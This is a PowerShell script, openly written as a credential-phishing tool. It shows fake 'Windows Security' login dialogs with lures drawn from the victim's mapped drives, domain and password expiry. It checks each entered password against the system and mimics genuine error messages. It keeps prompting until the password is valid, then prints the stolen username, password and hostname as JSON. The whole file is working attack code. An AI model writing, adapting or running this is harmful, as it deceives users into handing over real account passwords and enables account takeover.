# Version aware or my attempt at it... for PS 5.1 and 7+.
# Not everything has been fully tested, but I wanted to just get the general idea down... will test more later.
 $username = "$env:username"
 $domain = "$env:userdomain"
 $full = "$username"
 $delayPrompts = 2 # Seconds between prompts.

# Dynamically get the mapped network drivers... this will be used as part of the login prompt.
 $mappedDrives = (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.DisplayRoot }) | Select-Object -First 1 -ExpandProperty DisplayRoot

 # Check if password is expiring soon or not. (domain only; silently skips on local/workgroup)
 # No idea if all this domain stuff works because haven't been able to test fully on domain joined vm... I assumed it works fine.
 $expiryLure = $false
 try {
     $rawExpiry = ((net user $env:USERNAME /domain 2>$null) | Where-Object { $_ -match 'Password expires' }) -replace '.*Password expires\s*',''
     if ($rawExpiry -and $rawExpiry -notmatch 'Never') {
         if ([datetime]::Parse($rawExpiry) -lt (Get-Date).AddDays(14)) { $expiryLure = $true }
     }
 } catch { }

# There were more options for this, but I figured that this looks the most authentic.
 $scenarios = @()
 if ($mappedDrives) {
     $scenarios += @{ Caption = "Windows Security"; Message = "Enter your credentials to connect to: $mappedDrives" }
 }
 $scenarios += @{ Caption = "Windows Security"; Message = "Connecting to: $domain\$full" }
 if ($expiryLure) {
     $scenarios += @{ Caption = "Windows Security"; Message = "Your password is about to expire. Re-enter your credentials to update it." }
 }

 $chosen = Get-Random -Maximum $scenarios.Count
 $promptCaption = $scenarios[$chosen].Caption
 $promptMessage = $scenarios[$chosen].Message

##########################################################################

if (-not ('CredCheck' -as [type])) {
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class CredCheck {
    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool LogonUser(string user, string domain, string password,
        int logonType, int logonProvider, out IntPtr token);
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr handle);
}
"@
}

function testCredentials(){
    $token = [IntPtr]::Zero
    $u = $phish.CredentialUsername
    if ($u -like '*\*') { $d, $u = ($u -split '\\', 2) } else { $d = $env:COMPUTERNAME }
    $ok = [CredCheck]::LogonUser($u, $d, $phish.CredentialPassword, 3, 0, [ref]$token)
    $script:authError = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()   # Before CloseHandle. Tt clobbers last error.
    if ($token -ne [IntPtr]::Zero) { [void][CredCheck]::CloseHandle($token) }
    return $ok
}

# Detect PS version & load appropriate code...
 $psMajor = $PSVersionTable.PSVersion.Major

if ($psMajor -le 5) {
    # PS 5.1: WinRT CredentialPicker
    # The old way... tried and true from the original.
    Add-Type -AssemblyName System.Runtime.WindowsRuntime
    $asTask = ([System.WindowsRuntimeSystemExtensions].GetMethods() | `
? { $_.Name -eq 'AsTask' -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' })[0]
    [void][Windows.Security.Credentials.UI.CredentialPicker, Windows.Security.Credentials.UI, ContentType = WindowsRuntime]
    $asTask = $asTask.MakeGenericMethod(([Windows.Security.Credentials.UI.CredentialPickerResults]))
    $opt = [Windows.Security.Credentials.UI.CredentialPickerOptions]::new()
    $opt.CredentialSaveOption = [Windows.Security.Credentials.UI.CredentialSaveOption]::Hidden   # No checkbox. From testing, when checked, it would save the credentials and this would lead for the script to print the saved credentials which is problematic.
    $opt.AuthenticationProtocol = 0
    $opt.Caption = $promptCaption
    $opt.Message = $promptMessage
    $opt.TargetName = '1'

    function invokePrompt(){
        return $asTask.Invoke($null, @(([Windows.Security.Credentials.UI.CredentialPicker]::PickAsync($opt)))).Result
    }
}
else {
    # PS 7+: native CredUIPromptForWindowsCredentials via P/Invoke
    # I have no idea if this works, but I added it because I read Microsoft is going to try to deprecate PS 5.1 or something like that...
    if (-not ('CredUI' -as [type])) {
    Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Text;

public class CredUI {
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Auto)]
    public struct CREDUI_INFO {
        public int cbSize;
        public IntPtr hwndParent;
        public string pszMessageText;
        public string pszCaptionText;
        public IntPtr hbmBanner;
    }

    [DllImport("credui.dll", CharSet = CharSet.Auto)]
    public static extern int CredUIPromptForWindowsCredentials(
        ref CREDUI_INFO pUiInfo,
        int dwAuthError,
        ref uint pulAuthPackage,
        IntPtr pvInAuthBuffer,
        uint ulInAuthBufferSize,
        out IntPtr ppvOutAuthBuffer,
        out uint pulOutAuthBufferSize,
        ref int pfSave,
        int dwFlags);

    [DllImport("credui.dll", CharSet = CharSet.Auto)]
    public static extern bool CredUnPackAuthenticationBuffer(
        int dwFlags,
        IntPtr pAuthBuffer,
        uint cbAuthBuffer,
        StringBuilder szUsername,
        ref uint pcchMaxUserName,
        StringBuilder szDomainName,
        ref uint pcchMaxDomainame,
        StringBuilder szPassword,
        ref uint pcchMaxPassword);

    [DllImport("credui.dll")]
    public static extern void CredFree(IntPtr buffer);
}
"@
    }

    function invokePrompt(){
        $uiInfo = New-Object CredUI+CREDUI_INFO
        $uiInfo.cbSize = [System.Runtime.InteropServices.Marshal]::SizeOf([type][CredUI+CREDUI_INFO])

        # Error text. More authentic.
        $uiError = ''
        if ($authError -eq 1326)     { $uiError = "The user name or password is incorrect. Try again." }
        elseif ($authError -eq 1909) { $uiError = "The referenced account is currently locked out and may not be logged on to." }
        elseif ($authError -eq 1330 -Or $authError -eq 1907) { $uiError = "The password for this account has expired." }

        if ($uiError) { $uiInfo.pszMessageText = "$promptMessage`n`n$uiError" } else { $uiInfo.pszMessageText = $promptMessage }
        $uiInfo.pszCaptionText = $promptCaption

        $authPackage = [uint32]0
        $outBuffer = [IntPtr]::Zero
        $outSize = [uint32]0
        $save = [int]0

        $hr = [CredUI]::CredUIPromptForWindowsCredentials(
            [ref]$uiInfo, $authError, [ref]$authPackage,   # dwAuthError passed too. Some builds render their own banner.
            [IntPtr]::Zero, 0,
            [ref]$outBuffer, [ref]$outSize,
            [ref]$save, 0x1) # 0x1 = CREDUIWIN_GENERIC

        if ($hr -ne 0) { return $null }

        $maxUser = 256; $maxDomain = 256; $maxPass = 256
        $sbUser = New-Object System.Text.StringBuilder $maxUser
        $sbDomain = New-Object System.Text.StringBuilder $maxDomain
        $sbPass = New-Object System.Text.StringBuilder $maxPass

        [void][CredUI]::CredUnPackAuthenticationBuffer(
            0, $outBuffer, $outSize,
            $sbUser, [ref]$maxUser,
            $sbDomain, [ref]$maxDomain,
            $sbPass, [ref]$maxPass)

        [CredUI]::CredFree($outBuffer)

        $u = $sbUser.ToString()
        $d = $sbDomain.ToString()
        $p = $sbPass.ToString()
        if ($d) { $u = "$d\$u" }

        # PSO with matching property names so the main loop doesn't care which backend ran
        $resultObj = New-Object PSObject
        Add-Member -InputObject $resultObj -MemberType NoteProperty -Name CredentialUsername -Value $u
        Add-Member -InputObject $resultObj -MemberType NoteProperty -Name CredentialPassword -Value $p
        return $resultObj
    }
}

 $count = 0
 $cancels = 0
 $authError = 0
 $maxCancels = 3 
 $errorLine = ''
 $ErrorActionPreference = 'SilentlyContinue'
[system.collections.arraylist]$harvestCredentials = @()
while ($validPassword -ne $true){
    start-sleep -s $delayPrompts

    if ($opt) {   # WinRT path: error text rides on the body message
        if ($errorLine) { $opt.Message = "$promptMessage`n`n$errorLine" } else { $opt.Message = $promptMessage }
    }
    $phish = invokePrompt

    if ($null -eq $phish -Or !($phish.CredentialPassword) -Or !($phish.CredentialUsername)){
        $errorLine = ''   # Cancel isn't an auth failure.
        $authError = 0
        $cancels++
        if ($cancels -ge $maxCancels) { break }   # if maxCancels reached, quietly end our loop.
        Continue
    }

    $validPassword = testCredentials
    if ($validPassword){
        [void]$harvestCredentials.Add([PSCustomObject]@{
            username = $phish.CredentialUsername
            password = $phish.CredentialPassword
        })
    } else {
        $errorLine = "The user name or password is incorrect. Try again." # Our lovely eror that is printed.
    }
    $count++
}

 if ($harvestCredentials.Count -gt 0){
     [PSCustomObject]@{
         desktop  = $env:COMPUTERNAME
         username = $harvestCredentials[0].username
         password = $harvestCredentials[0].password
     } | ConvertTo-Json -Compress # Print out as a one line json object thingie magiber.
 }